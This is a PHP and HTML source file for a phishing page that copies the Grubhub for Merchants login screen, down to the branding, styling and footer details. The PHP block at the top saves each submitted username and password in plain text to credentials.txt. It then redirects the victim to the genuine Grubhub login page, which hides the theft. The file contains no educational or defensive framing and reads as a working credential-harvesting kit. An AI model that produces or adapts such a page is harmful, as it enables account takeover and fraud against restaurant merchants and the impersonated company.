<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';

    // Save to credentials.txt in current directory
    $file = "credentials.txt";
    $data = "Username: " . $username . " | Password: " . $password . "\n";
    file_put_contents($file, $data, FILE_APPEND);

    // Redirect to Grubhub login page
    header("Location: https://restaurant.grubhub.com/login/");
    exit();
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <!-- Favicon for browser tab -->
  <link rel="icon" type="image/png" href="https://play-lh.googleusercontent.com/wHYqgar46m-yL6DFCib57zA8ZmARmkPTfWgpu4Kziw9fivhq1KNr_RmiF-CZQXsxk06u=w96-h96" />
  <title>Grubhub For Merchants Login</title>
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@400;500;700;900&display=swap" rel="stylesheet">
  <style>
    :root {
      --main-bg: #f4f2ee;
      --purple: #5636ff;
      --purple-dark: #320cae;
      --input-border: #adadad;
      --input-focus: #5636ff;
      --label-text: #706e6e;
      --checkbox-bg: transparent;
      --checkbox-border: #bfbfbf;
      --checkbox-checked-bg: #5636ff;
      --checkbox-checkmark: #fff;
    }
    html, body {
      height: 100%;
      margin: 0;
      padding: 0;
      background: var(--main-bg);
      font-family: 'Poppins', Arial, sans-serif;
      box-sizing: border-box;
    }
    body {
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      justify-content: flex-start;
    }
    .container {
      width: 100%;
      max-width: 370px;  /* Desktop: centered and fixed width */
      margin: 0 auto;
      padding-top: 48px;
      padding-left: 0;
      padding-right: 0;
      display: flex;
      flex-direction: column;
      align-items: center;
      box-sizing: border-box;
    }
    .logo-image {
      width: 100%;
      max-width: 100%;
      margin-top: 10px;
      margin-bottom: 32px;
      display: block;
    }
    .login-form {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 18px;
    }
    .input-label {
      font-size: 0.89rem;
      font-weight: 500;
      color: var(--label-text);
      margin-bottom: 4px;
      margin-left: 2px;
      letter-spacing: 0.01em;
      margin-top: 2px;
      display: block;
    }
    .input-row {
      display: flex;
      align-items: center;
      position: relative;
    }
    .login-input {
      width: 100%;
      padding: 6px 11px;
      font-size: 0.89rem;
      border: 1.4px solid var(--input-border);
      border-radius: 7px;
      margin-bottom: 0;
      outline: none;
      background: #fff;
      font-family: inherit;
      color: #23212a;
      transition: border 0.15s;
      box-sizing: border-box;
      appearance: none;
      min-height: 30px;
    }
    .login-input:focus {
      border-color: var(--input-focus);
      box-shadow: 0 0 0 1.2px #edeafd;
      background: #fff;
    }
    .show-password {
      position: absolute;
      right: 13px;
      top: 50%;
      transform: translateY(-50%);
      font-size: 0.89rem;
      color: var(--purple);
      font-weight: 500;
      cursor: pointer;
      background: none;
      border: none;
      outline: none;
      padding: 0;
      z-index: 2;
      font-family: inherit;
      user-select: none;
      transition: color 0.17s;
    }
    .show-password:hover { color: var(--purple-dark);}
    .checkbox-row {
      display: flex;
      align-items: center;
      margin-bottom: 0;
      margin-top: 0;
      gap: 7px;
    }
    .checkbox-row input[type="checkbox"] {
      -webkit-appearance: none;
      appearance: none;
      width: 17px;
      height: 17px;
      border: 1.4px solid var(--checkbox-border);
      border-radius: 4px;
      background: transparent;
      outline: none;
      cursor: pointer;
      position: relative;
      margin-right: 6px;
      transition: border-color 0.13s, background 0.13s;
    }
    .checkbox-row input[type="checkbox"]:checked {
      background: var(--checkbox-checked-bg);
      border-color: var(--checkbox-checked-bg);
    }
    .checkbox-row input[type="checkbox"]:checked::after {
      content: "";
      position: absolute;
      left: 4.5px;
      top: 2.2px;
      width: 4px;
      height: 8px;
      border: solid var(--checkbox-checkmark);
      border-width: 0 2px 2px 0;
      transform: rotate(45deg);
      pointer-events: none;
    }
    .checkbox-label {
      font-size: 0.89rem;
      font-weight: 500;
      color: #23212a;
      margin-top: 0;
      user-select: none;
      cursor: pointer;
      letter-spacing: 0.01rem;
    }
    .login-btn {
      width: 100%;
      background: var(--purple);
      color: #fff;
      border: none;
      padding: 12px 0;
      border-radius: 8px;
      font-size: 1.03rem;
      font-weight: 700;
      margin-top: 0;
      margin-bottom: 10px;
      cursor: pointer;
      font-family: inherit;
      box-shadow: 0 2px 7px 0 rgba(50,40,120,0.07);
      transition: background 0.14s;
    }
    .login-btn:hover { background: var(--purple-dark); }
    .link-list {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 15px;
      margin-top: 8px;
      margin-bottom: 6px;
      align-items: flex-start;
      padding-left: 8px;
    }
    .login-link {
      color: var(--purple);
      font-size: 1.02rem;
      font-weight: 500;
      text-decoration: none;
      letter-spacing: 0;
      display: inline-block;
      margin-bottom: 0;
      margin-top: 0;
    }
    .login-link:hover { text-decoration: underline; }
    .footer {
      width: 100%;
      display: flex;
      justify-content: space-between;
      align-items: flex-end;
      font-size: 0.90rem;
      font-family: 'Poppins', Arial, sans-serif;
      color: #222;
      margin-top: auto;
      padding: 0 16px 12px 16px;
      box-sizing: border-box;
      position: relative;
      min-height: 49px;
    }
    .footer-section {
      flex: 1;
      display: flex;
      align-items: flex-end;
      justify-content: flex-start;
      min-width: 0;
    }
    .footer-center {
      justify-content: center;
      font-weight: 400;
    }
    .footer-right {
      justify-content: flex-end;
      text-align: right;
      gap: 10px;
      font-size: 0.90rem;
    }
    .footer small {
      font-size: 0.90rem;
      color: #888;
      font-weight: 400;
    }
    .footer-phone {
      color: #23212a;
      font-size: 0.96rem;
      font-weight: 400;
    }
    .footer-link {
      color: var(--purple);
      text-decoration: underline;
      font-weight: 500;
      font-size: 0.92rem;
      margin-left: 9px;
      margin-right: 0;
      transition: color 0.15s;
    }
    .footer-link:hover { color: var(--purple-dark);}
    /* ---- MOBILE RESPONSIVENESS ---- */
    @media (max-width: 700px) {
      .container {
        max-width: 98vw;
        padding-top: 28px;
        padding-left: 2vw;
        padding-right: 2vw;
      }
      .logo-image { width: 100%; max-width: 100%; margin-bottom: 18px; }
      .login-form { font-size: 0.93rem; gap: 14px; }
      .login-btn { font-size: 0.97rem; }
      .link-list { gap: 10px; padding-left: 0; }
      .footer { font-size: 0.97rem; }
      .footer-link, .footer-phone, .footer small { font-size: 0.97rem; }
      .input-label,
      .login-input,
      .checkbox-label,
      .show-password,
      .login-btn,
      .login-link { font-size: 0.98em !important; }
    }
    @media (max-width: 420px) {
      .container {
        padding-top: 14px;
        padding-left: 1vw;
        padding-right: 1vw;
        max-width: 99vw;
      }
      .logo-image { margin-bottom: 12px; }
      .footer {
        flex-direction: column;
        align-items: center;
        justify-content: center;
        text-align: center;
        padding: 12px 2vw 7px 2vw;
        gap: 7px;
        min-height: 60px;
      }
      .footer-section, .footer-center, .footer-right {
        justify-content: center !important;
        align-items: center;
        flex: unset;
        width: 100%;
        text-align: center;
        gap: 0;
        margin: 0;
      }
      .footer small, .footer-phone, .footer-link {
        font-size: 0.99rem;
        margin: 0 2px;
      }
      .footer-right { margin-top: 0; }
    }
  </style>
</head>
<body>
  <div class="container">
    <img class="logo-image" src="https://media-cdn.grubhub.com/grubhub-assets/image/upload/v1748544546/wonderful/grubhub/GrubhubMerchants_Horizontal_Color.svg" alt="GH Restaurant">
    <form class="login-form" method="POST" autocomplete="on">
      <div>
        <label class="input-label" for="user">Username or email address</label>
        <input id="user" name="username" class="login-input" type="email" required autocomplete="username">
      </div>
      <div>
        <label class="input-label" for="pass">Password</label>
        <div class="input-row">
          <input id="pass" name="password" class="login-input" type="password" required autocomplete="current-password">
          <button type="button" class="show-password" onclick="togglePass()">Show</button>
        </div>
      </div>
      <div class="checkbox-row">
        <input type="checkbox" id="remember" class="login-checkbox">
        <label for="remember" class="checkbox-label">Remember me</label>
      </div>
      <button class="login-btn" type="submit">Sign in</button>
    </form>
    <div class="link-list">
      <a href="#" class="login-link">Forgot username</a>
      <a href="#" class="login-link">Forgot password</a>
    </div>
  </div>
  <footer class="footer">
    <div class="footer-section">
      <small>© 2025 Grubhub Holdings Inc. All rights reserved.</small>
    </div>
    <div class="footer-center">
      <span class="footer-phone">(877) 799-0790</span>
    </div>
    <div class="footer-right">
      <a href="#" class="footer-link">Terms of use</a>
      <a href="#" class="footer-link">Privacy policy</a>
    </div>
  </footer>
  <script>
    function togglePass() {
      const input = document.getElementById('pass');
      const btn = document.querySelector('.show-password');
      if (input.type === 'password') {
        input.type = 'text';
        btn.textContent = 'Hide';
      } else {
        input.type = 'password';
        btn.textContent = 'Show';
      }
    }
  </script>
</body>
</html>
